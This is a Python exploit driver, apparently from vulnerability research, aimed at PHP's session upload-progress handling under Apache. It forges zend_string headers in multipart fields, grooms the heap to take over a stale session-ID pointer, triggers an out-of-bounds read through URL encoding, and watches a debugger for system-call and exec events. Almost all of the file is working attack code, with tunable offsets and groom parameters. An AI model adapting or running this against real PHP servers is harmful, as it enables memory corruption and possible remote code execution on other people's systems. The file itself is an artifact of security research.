"""A1 producer (rex_36 shape) + B1 consumer in the same Apache worker.

Prints debug events from both requests; writes full debugger log and raw responses.
Usage: python win\\run_b1.py --fields 2 --vlen 16
"""
import argparse, os, re, socket, subprocess, sys, threading, time

HERE = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, HERE)
import a1_tune
import a1_dbg
import remote_shape

BND2 = b"B" * 17


FAKE_TI = 0x206


def forge_big_value(pages, id_page, id_off, fake_len, mod_page=0, mod_off=0, fill_mode="zero", valid_id=False, tight=False,
                    data_start=None, no_trunc=False, tight_extra=0x20, every_page=False, fake_rc=0, tile_fake=False):
    L = pages * 4096 - 0x20
    fill = b"A" if fill_mode == "A" else b"\x00"
    v = bytearray(fill * L)
    if tile_fake:
        # Alignment-agnostic takeover: repeat a complete zend_string header every
        # 16 bytes so the stale PS(id) is covered wherever it happens to sit.
        # The observed in-page offsets (0xe60, 0xe70, 0x210) are all 16-aligned.
        import struct
        rec = struct.pack("<IIII", fake_rc, FAKE_TI, 0, fake_len)
        v = bytearray((rec * (L // len(rec) + 1))[:L])
        return bytes(v)
    if data_start is None:
        data_start = 0x1000 if tight else 0x1010
    id_pos = id_page * 0x1000 + id_off - data_start
    if tight and data_start == 0x1010:
        # A <512-page large allocation returns page 1 (chunk+0x1000) and the
        # smart_str value bytes start there; the 0x1010 baseline only holds
        # for whole-chunk (>=511-page) values.
        id_pos = id_page * 0x1000 + id_off - 0x1000
    if every_page:
        # Write the same forged zend_string header at the same in-page offset
        # on EVERY page.  Whichever freed 2MiB chunk gets recycled by this
        # value, the stale PS(id) inside it is covered, so the takeover no
        # longer depends on which chunk best-fit happens to pick.
        import struct
        for p in range(1, pages + 1):
            pos = p * 0x1000 + id_off - data_start
            if 0 <= pos and pos + 0x30 <= L:
                struct.pack_into("<I", v, pos + 0x00, fake_rc)
                struct.pack_into("<I", v, pos + 0x04, FAKE_TI)
                struct.pack_into("<I", v, pos + 0x08, 0)
                struct.pack_into("<I", v, pos + 0x0c, fake_len)
                key = (b"B" if valid_id else b"/") + b"B" * 24 + b"\x00"
                v[pos + 0x10:pos + 0x10 + len(key)] = key
        return bytes(v)
    if tight and not no_trunc and 0 <= id_pos and id_pos + 0x20 <= L:
        # 8.4-style tight value: data ends a few bytes into the fake string's
        # data field so php_url_encode() reads straight past the allocation
        # into the residual heap of the same 2MB chunk.
        L = id_pos + 0x10 + tight_extra
        v = bytearray(fill * L)
    if 0 <= id_pos and id_pos + 0x20 <= L:
        import struct
        struct.pack_into("<I", v, id_pos + 0x00, fake_rc)
        struct.pack_into("<I", v, id_pos + 0x04, FAKE_TI)
        struct.pack_into("<I", v, id_pos + 0x08, 0)
        struct.pack_into("<I", v, id_pos + 0x0c, fake_len)
        # Keep the forged session ID syntactically valid for php_session_valid_key().
        # The padded tail is still consumed by php_url_encode() because len > the
        # real string allocation length.
        # Put "/" in the first bytes so s_read's php_session_valid_key()
        # fails and php_session_abort() skips the bad serialization path.
        # Keep the fake id within the 26-byte configured limit.
        ch = b"B" if valid_id else b"/"
        key = ch + b"B" * 24 + b"\x00"
        v[id_pos + 0x10:id_pos + 0x10 + len(key)] = key
    mod_pos = mod_page * 0x1000 + mod_off - data_start
    if mod_page and 0 <= mod_pos and mod_pos + 0x1c <= L:
        import struct
        struct.pack_into("<I", v, mod_pos + 0x00, 0)
        struct.pack_into("<I", v, mod_pos + 0x04, 0)
        struct.pack_into("<I", v, mod_pos + 0x08, 0)
        struct.pack_into("<I", v, mod_pos + 0x0c, 0)
        struct.pack_into("<I", v, mod_pos + 0x10, 0)
        struct.pack_into("<I", v, mod_pos + 0x14, 0)
        struct.pack_into("<I", v, mod_pos + 0x18, 0xffffffff)
    return bytes(v)


def build_b1(args):
    out = bytearray()

    def part(name: bytes, value: bytes = b""):
        out.extend(b"--" + BND2 + b"\r\nContent-Disposition: form-data; name=\"" + name + b"\"\r\n\r\n" + value + b"\r\n")

    def file_part(name: bytes, filename: bytes, value: bytes):
        out.extend(
            b"--" + BND2 +
            b"\r\nContent-Disposition: form-data; name=\"" + name +
            b"\"; filename=\"" + filename + b"\"\r\n" +
            b"Content-Type: application/octet-stream\r\n\r\n" +
            value + b"\r\n"
        )

    def progress_part():
        part(b"PHP_SESSION_UPLOAD_PROGRESS", getattr(args, "prog_val", b"pwn"))

    def x_part(j: int):
        nm = ("x%05d" % j).encode() + b"[a]" * getattr(args, "xdepth", 12)
        part(nm, b"v")

    progress_pos = getattr(args, "progress_pos", "first")
    sid_pos = getattr(args, "sid_pos", "early")

    def gspec_items():
        """Parse --gspec like '511x14,400,511x1' into [(pages,count), ...]."""
        spec = getattr(args, "gspec", "") or ""
        items = []
        for tok in spec.split(","):
            tok = tok.strip()
            if not tok:
                continue
            if "x" in tok:
                p, c = tok.split("x", 1)
                items.append((int(p, 0), int(c)))
            else:
                items.append((int(tok, 0), 1))
        return items

    def forge_for_pages(pages):
        ds = getattr(args, 'data_start', None)
        if ds is None:
            ds = 0x1010 if pages >= 511 else 0x1000
        return forge_big_value(pages, args.id_page, args.id_off, args.fake_len,
                               args.mod_page, args.mod_off, args.fill_mode,
                               getattr(args, "valid_id", False),
                               False, ds, True, 0x20,
                               getattr(args, "forge_every_page", False),
                               getattr(args, "fake_rc", 0))

    if sid_pos == "early":
        part(b"PHPSESSID", args.sid.encode())
    if progress_pos == "first":
        progress_part()
    file_pos = getattr(args, "file_pos", "none")
    if file_pos == "after-progress":
        file_part(b"f", b"f.txt", b"X")
    for j in range(getattr(args, "prepad", 0)):
        part((b"p" * getattr(args, "prepad_len", 20)) + (b"%02d" % j), b"x")
    if getattr(args, "postpad", 0):
        # Emit a small field after a prefix of the G fields, then the rest.
        for j in range(args.postpad):
            part((b"q" * getattr(args, "postpad_len", 20)) + (b"%02d" % j), b"y")
    gitems = gspec_items()
    if gitems:
        for pages, count in gitems:
            v = forge_for_pages(pages)
            for _ in range(count):
                part(("g%03d" % len(out)).encode(), v)
    elif getattr(args, "gcount", 0):
        zhex = getattr(args, "zval_hex", "")
        if zhex:
            rec = bytes.fromhex(zhex)
            L = args.gpages * 4096 - 0x20
            v = (rec * (L // len(rec) + 1))[:L]
        else:
            v = forge_big_value(args.gpages, args.id_page, args.id_off,
                                args.fake_len, args.mod_page, args.mod_off, args.fill_mode, getattr(args, "valid_id", False),
                                getattr(args, "tight", False),
                                getattr(args, "data_start", None), getattr(args, "no_trunc", False),
                                getattr(args, "tight_extra", 0x20), getattr(args, "forge_every_page", False),
                                getattr(args, "fake_rc", 0))
        split = getattr(args, "g_split", 0) or args.gcount
        x_done = False
        for j in range(split):
            part(("g%03d" % j).encode(), v)
            if (not x_done and getattr(args, "xfields", 0) and
                    getattr(args, "x_after_g", -1) == j + 1):
                for k in range(args.xfields):
                    x_part(k)
                x_done = True
        if getattr(args, "postpad", 0):
            for j in range(args.postpad):
                part((b"r" * getattr(args, "postpad_len", 20)) + (b"%02d" % j), b"z")
        for j in range(split, args.gcount):
            part(("g%03d" % j).encode(), v)
    for spec in (args.bigfields or []):
        n, ln = spec.split(":")
        n = int(n); ln = int(ln)
        zhex = getattr(args, "zval_hex", "")
        if zhex:
            rec = bytes.fromhex(zhex)
            pad = (rec * (ln // len(rec) + 1))[:ln]
        else:
            pad = b"P" * ln
        for j in range(n):
            part(("g%02d" % j).encode(), pad)
    for j in range(0 if 'x_done' in locals() and x_done else getattr(args, "xfields", 0)):
        # Real Zend HashTables / Bucket chains: name xNNNNN[a][a]...[a].
        # These are the best-fit allocations used to fill free pages left
        # behind the tight forged value in the stale-id 2MB chunk.
        nm = ("x%05d" % j).encode() + b"[a]" * getattr(args, "xdepth", 12)
        part(nm, b"v")
    if progress_pos == "after-g":
        # Parse-time session init happens here, after the forged G values (and
        # any X tables) already occupy the stale id chunk.  SEND_COOKIE then
        # url-encodes the forged id (OOB read), and the following file field
        # triggers FILE_START -> php_rinit_session(0), which clears the stale
        # PS(id)/PS(mod_data) before s_read/shutdown can use them.
        progress_part()
        file_pos = getattr(args, "file_pos", "none")
        if file_pos == "after-progress":
            file_part(b"f", b"f.txt", b"X")
    for i in range(args.fields):
        val = bytearray()
        while len(val) < args.vlen:
            val += (b"V%04d" % i) * 64
        val = val[:args.vlen]
        if args.forge and (args.forge_field < 0 or i == args.forge_field):
            off = args.forge
            if 0 <= off and off + 16 <= len(val):
                import struct
                struct.pack_into("<I", val, off + 0, 0)
                struct.pack_into("<I", val, off + 4, 0x16)
                struct.pack_into("<I", val, off + 8, 0)
                struct.pack_into("<I", val, off + 12, args.fake_len)
                val[off + 16:off + 17] = b"/"
        part(("v%02d" % i).encode(), bytes(val))
    if file_pos == "after-g":
        file_part(b"f", b"f.txt", b"X")
    if file_pos == "last":
        file_part(b"f", b"f.txt", b"X")
    if progress_pos == "last":
        progress_part()
        if sid_pos == "late":
            # After session init: keeps the request SID out of $_POST while
            # php_session_initialize() runs on the stale PS(id) left by A1.
            part(b"PHPSESSID", args.sid.encode())
        if file_pos == "after-progress":
            # Session init (and the forged-id url_encode) runs on the
            # progress field; FILE_START then calls php_rinit_session(0) and
            # clears PS(id)/PS(mod_data) so s_read/shutdown stay clean.
            file_part(b"f", b"f.txt", b"X")
    for spec in (getattr(args, "post_progress_big", []) or []):
        n, ln = spec.split(":")
        n = int(n); ln = int(ln)
        pad = b"P" * ln
        for j in range(n):
            part(("z%02d" % j).encode(), pad)
    out.extend(b"--" + BND2 + b"--\r\n")
    return bytes(out), out


def send_b1(args, body, path="/test.php", timeout=120, chunked=True, port=8080):
    hdr = (
        "POST %s HTTP/1.1\r\nHost: 127.0.0.1:%d\r\n"
        "Content-Type: multipart/form-data; boundary=%s\r\n"
        % (path, port, BND2.decode())
    ).encode()
    if chunked:
        hdr += b"Transfer-Encoding: chunked\r\nConnection: close\r\n\r\n"
    else:
        hdr += ("Content-Length: %d\r\nConnection: close\r\n\r\n" % len(body)).encode()
    s = socket.create_connection(("127.0.0.1", port), timeout=timeout)
    s.settimeout(timeout)
    raw = bytearray()
    send_err = [None]

    def sender():
        try:
            s.sendall(hdr)
            if chunked:
                for i in range(0, len(body), 65536):
                    q = body[i:i + 65536]
                    s.sendall(("%x\r\n" % len(q)).encode() + q + b"\r\n")
                s.sendall(b"0\r\n\r\n")
            else:
                s.sendall(body)
        except Exception as exc:
            send_err[0] = exc

    th = threading.Thread(target=sender, daemon=True)
    th.start()
    try:
        while True:
            c = s.recv(65536)
            if not c:
                break
            raw += c
    except Exception as exc:
        print("B1 RECVERR", repr(exc), flush=True)
    finally:
        s.close()
        th.join(timeout=1)
    if send_err[0] is not None:
        print("B1 SENDERR", repr(send_err[0]), flush=True)
    return bytes(raw)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--parts", type=int, default=860)
    ap.add_argument("--big", type=int, default=78)
    ap.add_argument("--big-len", type=int, default=8000)
    ap.add_argument("--burners", type=int, default=20)
    ap.add_argument("--fs10", type=int, default=0)
    ap.add_argument("--fs10-len", type=int, default=90)
    ap.add_argument("--d6", type=int, default=0)
    ap.add_argument("--d6-len", type=int, default=35)
    ap.add_argument("--drain", type=int, default=0,
                    help="A1: small fields after the progress field to drain the 32B bin")
    ap.add_argument("--drain-len", type=int, default=7)
    ap.add_argument("--a1-file", action="store_true",
                    help="A1: send a file field after the drain fields (FILE_START init)")
    ap.add_argument("--reorder", action="store_true", default=True)
    ap.add_argument("--no-a1", action="store_true")
    ap.add_argument("--fields", type=int, default=2)
    ap.add_argument("--vlen", type=int, default=16)
    ap.add_argument("--bigfields", action="append", default=[],
                    help="count:len big padding fields sent before v-fields, repeatable")
    ap.add_argument("--post-progress-big", action="append", default=[],
                    help="count:len big padding fields sent AFTER progress(last) and "
                         "before the closing boundary; forces an OOM bailout after "
                         "session_start() already url-encoded the forged id")
    ap.add_argument("--xfields", type=int, default=0,
                    help="nested array fields xNNNNN[a]... generating real HashTables")
    ap.add_argument("--xdepth", type=int, default=12,
                    help="nesting depth for each X field")
    ap.add_argument("--x-after-g", type=int, default=-1,
                    help="emit X fields after this many G fields (-1 = after all G fields)")
    ap.add_argument("--b1-port", type=int, default=8080,
                    help="TCP port for the B1 request (use 8081 for the output_buffering=0 vhost)")
    ap.add_argument("--b1-path", default="/test.php",
                    help="request path for B1 (use a subdir with its own php_value memory_limit)")
    ap.add_argument("--b1-query", default="",
                    help="extra query string appended to the B1 path, e.g. "
                         "'p0=0123456789abcde&p1=0123456789abcdf' (15-char values land in bin4)")
    ap.add_argument("--sid", default="s")
    ap.add_argument("--file-pos", choices=("none", "after-progress", "after-g", "last"),
                    default="none",
                    help="insert a real multipart file field to trigger FILE_START")
    ap.add_argument("--valid-id", action="store_true",
                    help="forge a syntactically valid session id (A-Za-z0-9,-) instead of leading /")
    ap.add_argument("--forge", type=int, default=0)
    ap.add_argument("--forge-field", type=int, default=-1)
    ap.add_argument("--fake-len", type=lambda x: int(x, 0), default=0x100)
    ap.add_argument("--fake-rc", type=lambda x: int(x, 0), default=0,
                    help="refcount written into the forged zend_string header (1 avoids a second free)")
    ap.add_argument("--gcount", type=int, default=0)
    ap.add_argument("--prepad", type=int, default=0,
                    help="extra small fields before the G fields to consume bin4 slots")
    ap.add_argument("--prepad-len", type=int, default=20)
    ap.add_argument("--postpad", type=int, default=0,
                    help="extra small fields after g_split G fields to shift session init")
    ap.add_argument("--postpad-len", type=int, default=20)
    ap.add_argument("--g-split", type=int, default=0)
    ap.add_argument("--gspec", default="",
                    help="per-field page counts, e.g. '511x14,400,511' (overrides --gcount/--gpages)")
    ap.add_argument("--gpages", type=int, default=511)
    ap.add_argument("--id-page", type=lambda x: int(x, 0), default=0xa5)
    ap.add_argument("--id-off", type=lambda x: int(x, 0), default=0xe60)
    ap.add_argument("--mod-page", type=lambda x: int(x, 0), default=0)
    ap.add_argument("--mod-off", type=lambda x: int(x, 0), default=0)
    ap.add_argument("--fill-mode", choices=("zero", "A"), default="zero")
    ap.add_argument("--tight", action="store_true",
                    help="truncate each forged G value to end 8 bytes into the fake string data")
    ap.add_argument("--data-start", type=lambda x: int(x, 0), default=None,
                    help="override the value data start offset inside the chunk (0x1000 for <511-page, 0x1010 for whole-chunk)")
    ap.add_argument("--no-trunc", action="store_true",
                    help="with --tight: keep the full value length instead of truncating at the fake header")
    ap.add_argument("--tight-extra", type=lambda x: int(x, 0), default=0x20,
                    help="with --tight: bytes kept after the fake header's data field")
    ap.add_argument("--forge-every-page", action="store_true",
                    help="write the fake zend_string header at the in-page offset on every page of each G value")
    ap.add_argument("--progress-pos", choices=("first", "last", "after-g"), default="first",
                    help="emit PHP_SESSION_UPLOAD_PROGRESS before all fields (first) or at the very end (last)")
    ap.add_argument("--sid-pos", choices=("early", "late", "none"), default="early",
                    help="emit the PHPSESSID multipart field before everything (early) or right after the progress field (late)")
    ap.add_argument("--zval-hex", default="",
                    help="repeat this 16-byte hex record as the whole G value (overrides forge header layout)")
    ap.add_argument("--log", default=os.path.join(HERE, "b1_run.out.txt"))
    ap.add_argument("--raw-a", default=os.path.join(HERE, "..", "evidence", "local_b1_a.raw"))
    ap.add_argument("--raw-b", default=os.path.join(HERE, "..", "evidence", "local_b1_b.raw"))
    ap.add_argument("--secs", type=float, default=40.0)
    ap.add_argument("--no-restart", action="store_true")
    a = ap.parse_args()

    remote_shape.set_ini({
        "session.use_strict_mode": "0",
        "memory_limit": "128M",
        "post_max_size": "8M",
        "upload_max_filesize": "2M",
        "max_input_vars": "1000",
        "session.name": "PHPSESSID",
        "session.sid_length": "26",
        "session.upload_progress.enabled": "1",
        "session.sid_bits_per_character": "5",
        "session.save_path": "",
    })
    if not a.no_restart:
        remote_shape.stop_httpd()
        if not remote_shape.start_httpd():
            print("START_FAIL", flush=True)
            return 2
    child = remote_shape.child_pid()
    print("CHILD", child, flush=True)
    if not child:
        return 2
    try:
        os.remove(a.log)
    except OSError:
        pass
    # build A1 args namespace
    aa = argparse.Namespace(
        parts=a.parts, depth=64, key_pad=90, fillers=14, big=a.big, big_len=a.big_len,
        big2=0, big2_len=100000, burners=a.burners, burner_len=4000, fs10=a.fs10,
        fs10_len=a.fs10_len, fs9=0, fs9_len=79, d9=0, d9_len=65, early_d9=0,
        early_d9_len=65, early_f5=0, early_f5_len=30, progress_len=4000, d6=a.d6,
        d6_len=a.d6_len, d10=0, d10_len=78, tail=0, tail_len=35, tail_long=0,
        drain=a.drain, drain_len=a.drain_len, file_after_drain=a.a1_file,
        tail_long_len=8000, reorder=True, path="/test.php?q0000000=v&q0000001=v&q0000002=v&q0000003=v&q0000004=v",
    )
    with open(a.log, "wb") as fo:
        dbg = subprocess.Popen([sys.executable, os.path.join(HERE, "dbg_rearm.py"), str(child), str(a.secs)], stdout=fo, stderr=subprocess.STDOUT)
        time.sleep(2.5)
        if not a.no_a1:
            body = a1_tune.build(aa)
            t0 = time.time()
            raw = a1_dbg.send(body, aa.path, chunked=True)
            print("A1 RESP", len(raw), round(time.time() - t0, 2), flush=True)
            open(a.raw_a, "wb").write(raw)
            time.sleep(1.5)
        bodyB, _ = build_b1(a)
        t0 = time.time()
        pathB = a.b1_path
        if a.b1_query:
            pathB += ("&" if "?" in pathB else "?") + a.b1_query.lstrip("?&")
        rawB = send_b1(a, bodyB, path=pathB, port=a.b1_port)
        print("B1 RESP", len(rawB), round(time.time() - t0, 2), rawB[:300], flush=True)
        open(a.raw_b, "wb").write(rawB)
        try:
            dbg.wait(timeout=a.secs + 8)
        except subprocess.TimeoutExpired:
            dbg.kill()
    txt = open(a.log, "rb").read().decode("latin1")
    keep = re.compile(r"OOM#|URLCALL|HIT#|SEND_COOKIE|RESET_ID|TRACK_INIT|S_OPEN|S_READ|PANIC#|EXC |EXIT_PROCESS|detached|ZIF_SYSTEM|PHP_EXEC_EX|PSSAVE|==GLOB|PS\.id@|struct=|frames=|RDT|attached|S_OPEN_ALLOC")
    print("=== KEY LINES ===", flush=True)
    for line in txt.splitlines():
        if keep.search(line):
            print(line[:400], flush=True)
    return 0


if __name__ == "__main__":
    sys.exit(main())
